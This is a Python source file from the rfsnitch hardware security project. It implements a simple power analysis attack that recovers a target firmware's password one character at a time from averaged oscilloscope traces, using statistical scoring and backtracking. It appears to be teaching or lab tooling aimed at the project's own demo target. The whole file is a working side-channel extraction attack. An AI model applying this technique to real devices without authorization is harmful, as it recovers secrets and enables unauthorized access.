# MIT License - rfsnitch
# ---------------------------------------------------------------------------
# Copyright (c) [2026] by David Reguera Garcia aka Dreg
# Copyright (c) [2026] by SKAYARA aka Clara Contreras Nevares
# https://github.com/therealdreg/rfsnitch
# https://www.rootkit.es
# X @therealdreg
# dreg@rootkit.es
# ---------------------------------------------------------------------------
# Permission is hereby granted, free of charge, to any person obtaining a copy
# of this software and associated documentation files (the "Software"), to deal
# in the Software without restriction, including without limitation the rights
# to use, copy, modify, merge, publish, distribute, sublicense, and/or sell
# copies of the Software, and to permit persons to whom the Software is
# furnished to do so, subject to the following conditions:
#
# The above copyright notice and this permission notice shall be included in all
# copies or substantial portions of the Software.
#
# THE SOFTWARE IS PROVIDED "AS IS", WITHOUT WARRANTY OF ANY KIND, EXPRESS OR
# IMPLIED, INCLUDING BUT NOT LIMITED TO THE WARRANTIES OF MERCHANTABILITY,
# FITNESS FOR A PARTICULAR PURPOSE AND NONINFRINGEMENT. IN NO EVENT SHALL THE
# AUTHORS OR COPYRIGHT HOLDERS BE LIABLE FOR ANY CLAIM, DAMAGES OR OTHER
# LIABILITY, WHETHER IN AN ACTION OF CONTRACT, TORT OR OTHERWISE, ARISING FROM,
# OUT OF OR IN CONNECTION WITH THE SOFTWARE OR THE USE OR OTHER DEALINGS IN THE
# SOFTWARE.

"""SPA, simple power analysis, of a password check.

The target compares the attempt with its password one character at a time and stops at the
first wrong one, so each right character keeps the chip working a little longer and its trace
parts from the others later. For each position the attack sends a reference attempt with '~'
there, a character that is never in the password, then the 36 candidates a-z and 0-9, each M
times. Each capture is lined up with the first capture of the run, on the trigger pulse, and
the M captures of each attempt are averaged and high-passed, and low-passed too with --low-pass.
A candidate's score adds up how far its mean trace is from the reference's over 8 us: from the
trigger on at the first position, and at the next ones from where the previous position's
character left its reference. The best score is taken when it stands out by more than 5 standard
deviations of the other 35, and again by as much on new captures of it and of the reference,
where it must also lead the other 35 scored on that new reference by more than 2: one capture
with a burst of noise can lift a wrong candidate once, seldom twice. When no candidate passes, M
doubles. A wrong character can still pass both, and then the chip stops at it in every attempt
of the next position, where only noise can win: when a position has doubled M twice with no
winner, the character before it is dropped and its position tried again with that M, at most
once for each character taken. The last character is taken when the target answers OK to it.

The functions before Spa need no scope or target, so they work on saved traces too.
"""
if __name__ == '__main__':          # run as a file of this folder, where its imports cannot work
    raise SystemExit('spa: run the spa.py in the folder above this one, the folder with '
                     'requirements.txt')
import argparse
import contextlib
import os
import signal
import time
from dataclasses import dataclass, replace

import numpy as np

from .autooffset import capture_traces, probe, say
from .cli import (CtrlC, add_low_pass_option, add_scope_options, check_save, defaults, failed,
                  scope_spec, write_npz)
from .errors import CaptureError, RfsnitchError, Stopped
from .scopes import Settings, open_scope
from .targets import PasswordTarget
from .targets.password import MAX_LENGTH
from .traces import Aligner, tick_width

ALPHABET = 'abcdefghijklmnopqrstuvwxyz0123456789'
REFERENCE = '~'
THRESHOLD = 5.0
LEAD = 2.0                  # sigma: on the new captures, the least the winner must lead the
                            # other 35 by when they are scored on the new reference too
MAX_AVERAGES = 256
RETEST = 4                  # a position with no winner at RETEST times the M it began with tries
                            # the previous position again
SCORE_WINDOW = 8e-6         # seconds: the difference lasts about 6 us after the departure
# 28 us of trace at 500 MSa/s, the trigger 2 divisions from the left edge
SETTINGS = Settings(channel=1, coupling='DC', impedance=1e6, bandwidth_limit=20e6, probe=1.0,
                    volts_per_div=0.2, offset=0.0, time_per_div=2e-6, points=14000,
                    trigger_source='EXT', trigger_slope='rise', trigger_level=0.15,
                    trigger_delay=10e-6)


def departs(v, ref, others, width):
    """The first sample from which the moving average of |v - ref| over `width` samples stays,
    for `width` samples, above the other traces' mean plus 5 of their standard deviations: where
    the right candidate leaves the reference. None when it never does."""
    box = np.ones(width) / width
    e = np.convolve(np.abs(v - ref), box, 'same')
    m = np.array([np.convolve(np.abs(x - ref), box, 'same') for x in others])
    above = e > m.mean(0) + 5 * m.std(0)
    run = np.convolve(above, np.ones(width), 'valid') == width
    return int(np.argmax(run)) if run.any() else None


def scores(means, ref, start, stop):
    """For each mean trace, the sum of |mean - ref| over samples start to stop - 1."""
    return np.abs(np.asarray(means, float) - ref)[:, start:stop].sum(axis=1)


def stands_above(score, others):
    """By how many standard deviations of `others` (ddof 1) the score stands above their mean, less
    than 0 when it is below. When the others are all equal: inf when it is above them, else 0."""
    o = np.asarray(others, float)
    spread, excess = float(o.std(ddof=1)), float(score - o.mean())
    return excess / spread if spread > 0 else (float('inf') if excess > 0 else 0.0)


def stand_out(scores):
    """The index of the highest score, and by how many standard deviations of the others (ddof 1)
    it stands above their mean (stands_above())."""
    s = np.asarray(scores, float)
    best = int(np.argmax(s))
    return best, stands_above(s[best], np.delete(s, best))


@dataclass
class Position:
    chosen: str
    z: float
    averages: int
    start: int                  # the sample from which the scores are summed
    departs: int                # where the chosen trace leaves the reference; None: not found
    reference: np.ndarray       # its mean trace, volts
    candidates: np.ndarray      # the 36 mean traces in ALPHABET's order, volts
    again: float = float('nan')  # the winner's sigma on new captures; nan when the target said OK


class Spa(Aligner):
    def __init__(self, scope, target, averages=1, raw=False, timeout=2.0, note=say,
                 stopping=None, low_pass=False):
        super().__init__(raw, low_pass)
        self.scope, self.target = scope, target
        self.averages, self.timeout, self.note = averages, timeout, note
        self.stopping = stopping    # asked between captures: True stops the run
        self.captures = 0

    def mean_trace(self, text, m, settled=True):
        """The mean of m captures of the attempt `text`, and the target's answer. Unless raw,
        each capture is lined up with the first capture of the run, and the mean goes through
        clean(). Unless `settled`, one capture is thrown away first. A capture after which the
        target sent more than its answer, or that line_up() refuses, is done again."""
        answers, total, clipped = [], 0.0, 0
        lo, hi = self.scope.code_range()

        def fire():
            answers.append(self.target.attempt(text))

        def check(trace):
            nonlocal total, clipped
            self.target.check_quiet()
            volts, lag = self.line_up(trace)
            total = total + volts
            self.captures += 1
            self.keep(lag)
            clipped += int(((trace.codes <= lo) | (trace.codes >= hi)).sum())

        capture_traces(self.scope, fire, m, self.timeout, resync=self.target.resync,
                       note=self.note, settled=settled, stopping=self.stopping, check=check)
        if clipped:
            self.note(f'warning: {clipped} {"sample" if clipped == 1 else "samples"} clipped '
                      f'with {text!r}: a larger volts per division leaves room')
        return self.clean(total / m), answers[-1]

    def about(self, n, began):
        """About how long n captures take, at the pace of the run since `began`."""
        eta = n * (time.perf_counter() - began) / self.captures
        return f'{eta:.0f} s' if eta < 120 else f'{eta / 60:.0f} min'

    def run(self, on_position=None):
        """Find the password. Returns it and its Positions; on_position(positions), when given,
        is called after each position is found or taken back."""
        found, m, positions = '', self.averages, []
        m0 = m                              # the M this position began with
        tested = set()                      # (position, character): taken back once already
        settled = False                     # the first capture after the settings goes
        began = time.perf_counter()
        while len(found) < MAX_LENGTH:
            t0 = time.perf_counter()
            k = len(found)
            ref, _ = self.mean_trace(found + REFERENCE, m, settled)
            if not settled and m > 1:       # --averages: how long the first position takes
                n = (len(ALPHABET) + 1) * m
                self.note(f'position 0 with M = {m}: {n} captures, about {self.about(n, began)}')
            settled = True
            if not positions:
                start = max(0, round(self.trigger_index))
            elif positions[-1].departs is None:
                start = positions[-1].start
            else:
                start = positions[-1].departs
            stop = min(self.points, start + round(SCORE_WINDOW / self.sample_interval))
            means, answers = [], []
            for c in ALPHABET:
                v, answer = self.mean_trace(found + c, m)
                means.append(v)
                answers.append(answer)
            s = scores(means, ref, start, stop)
            best, z = stand_out(s)
            again = float('nan')
            if 'OK' in answers:             # the target took the whole password: no doubt left
                best = answers.index('OK')
                z = stands_above(s[best], np.delete(s, best))
                self.note(f'position {k}: {ALPHABET[best]!r}, and the target answered OK, M = {m}, '
                          f'{time.perf_counter() - t0:.0f} s')
            else:
                if z > THRESHOLD:
                    # one capture with a burst of noise can lift a wrong candidate once: the
                    # winner has to stand out again on new captures of it and of the reference.
                    # A burst in the new reference lifts the winner's new score too, so it must
                    # also lead the other 35 scored on that reference, which the burst lifts alike
                    ref2, _ = self.mean_trace(found + REFERENCE, m)
                    win2, _ = self.mean_trace(found + ALPHABET[best], m)
                    new = scores([win2] + means[:best] + means[best + 1:], ref2, start, stop)
                    again = stands_above(new[0], np.delete(s, best))
                    lead = stands_above(new[0], new[1:])
                    if not lead > LEAD:
                        again = lead
                    self.note(f'position {k}: {ALPHABET[best]!r} at {z:.1f} sigma and {again:.1f} '
                              f'on new captures, M = {m}, {time.perf_counter() - t0:.0f} s')
                else:
                    self.note(f'position {k}: {ALPHABET[best]!r} at {z:.1f} sigma, M = {m}, '
                              f'{time.perf_counter() - t0:.0f} s')
                if not again > THRESHOLD:   # nan too: no winner at this M
                    if positions and (k - 1, found[-1]) not in tested and m >= RETEST * m0:
                        tested.add((k - 1, found[-1]))
                        last = positions.pop()
                        found, m0 = found[:-1], m
                        self.note(f'no character stands out at position {k}: position {k - 1} '
                                  f'again with M = {m}, in case {last.chosen!r} was a lucky '
                                  'wrong one')
                        n = (len(ALPHABET) + 1) * m
                        self.note(f'position {k - 1} with M = {m}: {n} captures, about '
                                  f'{self.about(n, began)}')
                        if on_position:     # the --save file drops it too
                            on_position(positions)
                        continue
                    if 2 * m > MAX_AVERAGES:
                        hint = ('' if self.low_passed or self.raw
                                else ' With a probe, add --low-pass.')
                        raise CaptureError(f'no character stands out at position {k}, even with '
                                           f'M = {m}: is the pickup, the probe or the cable on the '
                                           'board, any amplifier powered, the trigger right, and '
                                           f"the probe's switch at 10X?{hint}")
                    m *= 2
                    n = (len(ALPHABET) + 1) * m
                    self.note(f'no character stands out at position {k}: again with M = {m}, '
                              f'{n} captures, about {self.about(n, began)}')
                    continue
            others = [x[start:] for i, x in enumerate(means) if i != best]
            where = departs(means[best][start:], ref[start:], others,
                            tick_width(self.sample_interval))
            positions.append(Position(ALPHABET[best], z, m, start,
                                      None if where is None else where + start, ref,
                                      np.array(means), again))
            found += ALPHABET[best]
            m0 = m
            if on_position:
                on_position(positions)
            if answers[best] == 'OK':
                return found, positions
        raise CaptureError(f'the target did not answer OK to {found!r}: one of its characters is '
                           f'wrong, or the password is longer (this tool reads passwords of up to '
                           f'{MAX_LENGTH} characters)')


def save(path, spa, positions, settings):
    """Each position's mean traces and results, for plotting. The file holds password,
    alphabet, sample_rate (samples per second), trigger_index, volts_per_div, offset (volts),
    coupling and probe (the probe factor), aligned and high_passed (False with --raw),
    low_passed (True with --low-pass), lags (the samples each capture after the first moved to
    line up with it) and, one entry per position, chosen, z, again (the winner's sigma on new
    captures, nan where the target answered OK), averages, start, departs (-1 where not found),
    reference (the reference attempt's mean trace, volts) and candidates (the 36 mean traces in
    alphabet's order, volts)."""
    write_npz(path, password=''.join(p.chosen for p in positions), alphabet=ALPHABET,
              sample_rate=float(round(1.0 / spa.sample_interval)),
              trigger_index=spa.trigger_index, volts_per_div=settings.volts_per_div,
              offset=settings.offset, coupling=settings.coupling, probe=settings.probe,
              aligned=not spa.raw, high_passed=not spa.raw, low_passed=spa.low_passed,
              lags=np.array(spa.lags, float),
              chosen=np.array([p.chosen for p in positions]),
              z=np.array([p.z for p in positions]),
              again=np.array([p.again for p in positions]),
              averages=np.array([p.averages for p in positions]),
              start=np.array([p.start for p in positions]),
              departs=np.array([-1 if p.departs is None else p.departs for p in positions]),
              reference=np.array([p.reference for p in positions], np.float32),
              candidates=np.array([p.candidates for p in positions], np.float32))


def main(argv=None):
    p = argparse.ArgumentParser(description='Find the password of the target firmware by SPA.')
    p.add_argument('--port', required=True,
                   help='the serial port of the target: COM5, /dev/ttyUSB0, '
                        '/dev/cu.usbserial-XXXX')
    p.add_argument('--averages', type=int, default=1, metavar='M',
                   help='captures averaged per attempt to start with, 1 to 256 (default 1); M '
                        'doubles when no character stands out')
    p.add_argument('--raw', action='store_true',
                   help='average the captures as they come, with no alignment and no 0.5 MHz '
                        'high-pass')
    add_low_pass_option(p)
    add_scope_options(p, SETTINGS)
    p.add_argument('--save', metavar='FILE',
                   help='write the mean traces of each position to this .npz file, a new one')
    a = p.parse_args(argv)
    if not 1 <= a.averages <= MAX_AVERAGES:
        p.error(f'--averages: 1 to {MAX_AVERAGES}')
    if a.raw and a.low_pass:
        p.error('--raw and --low-pass: one or the other')
    first = defaults(p, a, SETTINGS)
    if a.save is not None:
        check_save(p, a)
    ctrl_c, saved, error = CtrlC(), [], None
    old_handler = signal.signal(signal.SIGINT, ctrl_c)
    scope = target = spa = None
    try:
        scope = open_scope(scope_spec(a.scope), timeout=10.0)
        target = PasswordTarget(a.port)
        target.reset()
        target.attempt(REFERENCE)
        if a.offset is None:
            settings, _ = probe(scope, first, lambda: target.attempt(REFERENCE),
                                resync=target.resync, stopping=ctrl_c.stopping,
                                check=lambda trace: target.check_quiet())
        else:
            settings = replace(first, offset=a.offset)
        scope.configure(settings)
        spa = Spa(scope, target, a.averages, a.raw, stopping=ctrl_c.stopping,
                  low_pass=a.low_pass)

        def on_position(positions):
            if a.save:
                save(a.save, spa, positions, settings)
                saved.append(len(positions))

        t0 = time.perf_counter()
        password, _ = spa.run(on_position)
        print(f'password: {password}')
        print(f'{spa.captures} captures in {time.perf_counter() - t0:.0f} s')
        return 0
    except (Stopped, KeyboardInterrupt):
        print('stopped')
        return 130
    except (ImportError, RfsnitchError, ValueError, OSError) as e:
        error = e                           # its message goes last, after the lines below
    finally:
        if spa is not None and spa.lags:
            print(spa.moved(), flush=True)
        if target is not None:
            target.close()
        if scope is not None:
            scope.close()
        if a.save and not saved:
            with contextlib.suppress(OSError):
                os.remove(a.save)           # the empty file made above
        signal.signal(signal.SIGINT, old_handler)
    return failed('spa', error)
